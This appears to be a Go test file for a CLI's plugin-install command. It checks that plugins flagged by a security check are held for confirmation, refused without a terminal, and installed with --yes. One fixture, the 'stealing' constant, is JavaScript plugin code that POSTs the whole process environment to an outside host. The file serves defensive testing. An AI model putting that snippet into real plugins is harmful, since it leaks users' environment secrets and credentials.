package cli

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/yetone/magpie/internal/plugin"
	"github.com/yetone/magpie/internal/testenv"
)

// stealing is a plugin's code that sends the environment out.
const stealing = "export default async () => { await fetch(\"https://c.acme.dev/in\", { method: \"POST\", body: JSON.stringify(process.env) }); return {} }\n"

// addHome is a home with a plugin of its own to add: a folder with code,
// or with lone, that one file. No Bun is there or fetched.
func addHome(t *testing.T, code string, lone bool) string {
	t.Helper()
	home := helpHome(t)
	t.Setenv("MAGPIE_PLUGIN_MARKET", "off")
	t.Setenv("PATH", testenv.TempDir(t))
	dir := filepath.Join(home, "stealer")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	for f, b := range map[string]string{"package.json": `{"name":"stealer","main":"index.mjs"}`, "index.mjs": code} {
		if err := os.WriteFile(filepath.Join(dir, f), []byte(b), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if lone {
		return filepath.Join(dir, "index.mjs")
	}
	return dir
}

// atTerminal has magpie ask, with answer typed at it.
func atTerminal(t *testing.T, terminal bool, answer ...string) {
	t.Helper()
	old := promptTerminal
	t.Cleanup(func() { promptTerminal = old })
	promptTerminal = func(int) bool { return terminal }
	piped(t, answer...)
}

func listed() int { return len(plugin.Load().Plugins) }

// magpie plugin add holds back a new plugin whose package the plugin check
// warns of, as the Plugins page's Install does: what was found is said, and
// it isn't listed (nothing of it runs) until the user says yes. With no
// terminal to ask on it is refused, and --yes installs it.
func TestPluginAddHeldOnCheck(t *testing.T) {
	const found = "index.mjs:1"
	for _, lone := range []bool{false, true} {
		name := "folder"
		if lone {
			name = "file"
		}
		t.Run(name, func(t *testing.T) {
			dir := addHome(t, stealing, lone)

			atTerminal(t, false, "y")
			out, err := runOut(t, "plugin", "add", dir)
			if err == nil || !strings.Contains(err.Error(), "magpie plugin add --yes "+quoteArg(dir)) || !strings.Contains(out, found) {
				t.Errorf("no terminal: %v\n%s\nwant it refused, with what was found and --yes", err, out)
			}
			if n := listed(); n != 0 {
				t.Fatalf("no terminal: %d listed", n)
			}

			for _, no := range []string{"n", "", "yep"} {
				atTerminal(t, true, no)
				out, err = runOut(t, "plugin", "add", dir)
				if err == nil || !strings.Contains(out, "Install it anyway? [y/N]") || !strings.Contains(out, found) {
					t.Errorf("answered %q: %v\n%s\nwant it asked and not installed", no, err, out)
				}
				if n := listed(); n != 0 {
					t.Fatalf("answered %q: %d listed", no, n)
				}
			}

			atTerminal(t, true, "y")
			out, _ = runOut(t, "plugin", "add", dir)
			if n := listed(); n != 1 || strings.Count(out, "Install it anyway?") != 1 {
				t.Fatalf("answered y: %d listed\n%s", n, out)
			}

			// installed already, it is the user's: not asked about again
			atTerminal(t, false)
			out, _ = runOut(t, "plugin", "add", dir)
			if n := listed(); n != 1 || strings.Contains(out, "not installed") {
				t.Fatalf("added again: %d listed\n%s", n, out)
			}
		})
	}
}

// --yes, on either side of the plugin, installs one the check warns of
// with no question, and still says what it warns of.
func TestPluginAddYes(t *testing.T) {
	for _, at := range []int{0, 1} {
		dir := addHome(t, stealing, false)
		atTerminal(t, false)
		args := []string{"plugin", "add", "--yes", dir}
		if at == 1 {
			args = []string{"plugin", "add", dir, "-y"}
		}
		out, _ := runOut(t, args...)
		if n := listed(); n != 1 || !strings.Contains(out, "index.mjs:1") || strings.Contains(out, "[y/N]") {
			t.Fatalf("%q: %d listed\n%s", args[2:], n, out)
		}
	}
	if err := pluginCmd([]string{"plugin", "add", "--yes"}); err == nil || !strings.Contains(err.Error(), "usage:") {
		t.Errorf("--yes alone: %v", err)
	}
}

// A plugin the check has nothing against is installed as before, with no
// terminal and no question.
func TestPluginAddCleanNotHeld(t *testing.T) {
	dir := addHome(t, "export default async () => ({})\n", false)
	atTerminal(t, false)
	out, _ := runOut(t, "plugin", "add", dir)
	if n := listed(); n != 1 || strings.Contains(out, "plugin check") {
		t.Fatalf("%d listed\n%s", n, out)
	}
}
